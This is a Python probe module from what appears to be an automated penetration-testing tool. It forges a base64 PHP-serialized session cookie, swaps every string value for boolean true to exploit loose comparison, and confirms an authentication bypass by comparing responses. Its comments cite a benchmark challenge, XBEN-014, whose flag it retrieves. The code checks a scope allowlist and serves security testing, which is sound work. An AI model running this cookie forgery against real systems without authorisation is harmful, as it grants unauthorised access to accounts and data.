"""Created: 2026-10-17 KST

Purpose: Confirm an authentication bypass through a serialized session cookie. Input is the
cookie name and its observed value; output is a ``UnsafeDeserialization`` finding when the
response class changes because a field's *type* changed. Dependencies: requests, core.diff_scorer,
core.response_evidence, core.php_serial.

A cookie that base64-decodes to ``a:N:{...}`` proves the app unserializes attacker-controlled
bytes and then compares the fields it finds. Where that comparison is PHP's loose ``==``,
replacing every string value with boolean ``true`` satisfies it against any non-empty secret, so
nothing has to be guessed - not even a username.

Three arms keep the verdict attributable to the type rather than the value: two different random
strings must produce the same response class, which establishes that the endpoint does not simply
echo whatever it is given, and the juggled arm must then land in a different class. An app that
compares strictly answers all three identically.
"""

from __future__ import annotations

import base64
import re
import secrets
from typing import Any

import requests

from sage.core import php_serial
from sage.core.diff_scorer import ResponseSnapshot
from sage.core.response_evidence import canonical_body
from sage.execution.probes.base import ProbeContext, register

#: A word this long appearing only in the juggled arm is substantive new content. Measured on
#: XBEN-014 the arm gains "Admin", "Congratulations", "flag" and the flag itself, while an app
#: that merely echoed the juggled value back would add the single character "1".
_MIN_NEW_WORD = 4
_WORD_RE = re.compile(r"[A-Za-z0-9_{}]{%d,}" % _MIN_NEW_WORD)


def _snapshot(response: Any, ctx: ProbeContext) -> ResponseSnapshot:
    return ResponseSnapshot(
        status=int(getattr(response, "status_code", 0) or 0),
        body=ctx.response_text(response),
        headers={str(k).lower(): str(v) for k, v in dict(getattr(response, "headers", {}) or {}).items()},
    )


def _canonical(snapshot: ResponseSnapshot, injected: list[str]) -> str:
    """Canonical response text with our own injected values masked out.

    Masking is what makes the two string arms comparable: without it they differ exactly where
    the app echoes the value back, and that difference says nothing about the comparison.
    """
    text = canonical_body(snapshot.body, snapshot.headers.get("content-type", "")).text
    # The placeholder must not be a word itself: a readable one made the string arms carry
    # tokens the juggled arm lacked, which read as "content was lost" and so confirmed an
    # application that merely echoed the value back.
    for value in injected:
        if value:
            text = text.replace(value, "\x00")
    return text


@register("serialized_cookie_probe")
def run(ctx: ProbeContext, step: dict, request_cfg: dict[str, Any]) -> dict:
    """Type-juggle a serialized session cookie and confirm a changed response class.

    params: ``cookie`` (name), ``value`` (observed cookie value), optional ``method``.
    """
    target = str(step.get("target", ""))
    timeout = int(step.get("timeout_sec", 60))
    method = str(request_cfg.get("method", "GET")).upper()
    # `cookie`/`value` is the documented shape. The aliases are accepted because the agentic
    # planner can propose this tool too and named them `cookie_name`/`cookie_value`, which made
    # the probe read an empty cookie and report "nothing to juggle" - a silent no-op is worse
    # than a wrong answer here, since it reads as "not vulnerable".
    cookie_name = str(request_cfg.get("cookie") or request_cfg.get("cookie_name") or "")
    cookie_value = str(request_cfg.get("value") or request_cfg.get("cookie_value") or "")
    url = ctx.build_url(target, request_cfg)
    allowlist = ctx.scope_allowlist(step)

    denial = ctx.scope_denial(url, allowlist)
    if denial is not None:
        return denial

    stdout_lines = [f"serialized_cookie_probe {url} cookie={cookie_name!r}"]
    decoded = php_serial.decode_base64(cookie_value)
    spans = php_serial.value_spans(decoded or "")
    if not cookie_name or spans is None:
        stdout_lines.append("not a top-level PHP serialized array; nothing to juggle")
        return {
            "observations": [],
            "stdout": "\n".join(stdout_lines),
            "stderr": "",
            "exit_code": 0,
            "runner": "builtin",
        }

    nonce = secrets.token_hex(4)
    arms = {
        "string_a": php_serial.rebuild(decoded, spans, php_serial.string_token(f"sage{nonce}a")),
        "string_b": php_serial.rebuild(decoded, spans, php_serial.string_token(f"sage{nonce}b")),
        "true": php_serial.rebuild(decoded, spans, php_serial.TRUE_TOKEN),
    }

    def send(payload: str) -> ResponseSnapshot | None:
        session = requests.Session()
        session.cookies.set(cookie_name, base64.b64encode(payload.encode()).decode())
        try:
            response, denied = ctx.request_with_scope(
                session,
                method=method,
                url=url,
                params={},
                data=None,
                json_body=None,
                headers={},
                timeout=timeout,
                allow_redirects=True,
                allowlist=allowlist,
                # The forged cookie is the whole experiment, so the runner's per-origin default
                # identity must not be layered on top of it.
                apply_session_defaults=False,
            )
        except (requests.Timeout, requests.RequestException) as exc:
            stdout_lines.append(f"request failed: {exc}")
            return None
        if denied is not None or response is None:
            return None
        return _snapshot(response, ctx)

    snapshots: dict[str, ResponseSnapshot] = {}
    for name, payload in arms.items():
        snapshot = send(payload)
        if snapshot is None:
            stdout_lines.append(f"arm {name}: no response")
            return {
                "observations": [],
                "stdout": "\n".join(stdout_lines),
                "stderr": "",
                "exit_code": 0,
                "runner": "builtin",
            }
        snapshots[name] = snapshot
        stdout_lines.append(f"arm {name}: status={snapshot.status} len={snapshot.length}")

    injected = [f"sage{nonce}a", f"sage{nonce}b"]
    canonical = {name: _canonical(snap, injected) for name, snap in snapshots.items()}
    value_stable = canonical["string_a"] == canonical["string_b"]
    string_words = set(_WORD_RE.findall(canonical["string_a"])) | set(
        _WORD_RE.findall(canonical["string_b"])
    )
    juggled_words = set(_WORD_RE.findall(canonical["true"]))
    new_words = sorted(juggled_words - string_words)
    # Both directions are required. An application that merely echoes the deserialized value
    # back would gain a word ("true") without losing the denial text, and that is not a changed
    # response class. On XBEN-014 the juggled arm gains "Admin"/"Congratulations"/the flag and
    # loses "Sorry"/"User".
    lost_words = sorted(
        word
        for word in set(_WORD_RE.findall(canonical["string_a"]))
        & set(_WORD_RE.findall(canonical["string_b"]))
        if word not in juggled_words
    )
    stdout_lines.append(
        f"value_stable={value_stable} new_words={new_words[:6]} lost_words={lost_words[:6]}"
    )

    findings: list[dict[str, Any]] = []
    if value_stable and new_words and lost_words:
        findings.append(
            {
                "vuln_class": "UnsafeDeserialization",
                "status": "confirmed",
                "confidence": 0.9,
                "rationale": (
                    f"Cookie '{cookie_name}' carries a PHP serialized array that the application "
                    "unserializes and compares. Replacing every string value with boolean true "
                    "changed the response class, while two different string values produced the "
                    "same class - so the comparison is loose (==) and any secret in it is "
                    "satisfied without being known."
                ),
                "signals": [
                    f"serialized_cookie:{cookie_name}",
                    "value_stable_across_strings",
                    f"new_content:{','.join(new_words[:4])}",
                    f"lost_content:{','.join(lost_words[:4])}",
                ],
                "source": "serialized_cookie",
            }
        )
        stdout_lines.append("CONFIRMED type-juggling bypass")

    return {
        "observations": ctx.diff_findings_to_observations(findings),
        "stdout": "\n".join(stdout_lines),
        "stderr": "",
        "exit_code": 0,
        "runner": "builtin",
        "poc_evidence": {
            "cookie": cookie_name,
            "forged_value": base64.b64encode(arms["true"].encode()).decode(),
            "decoded": arms["true"],
        },
    }
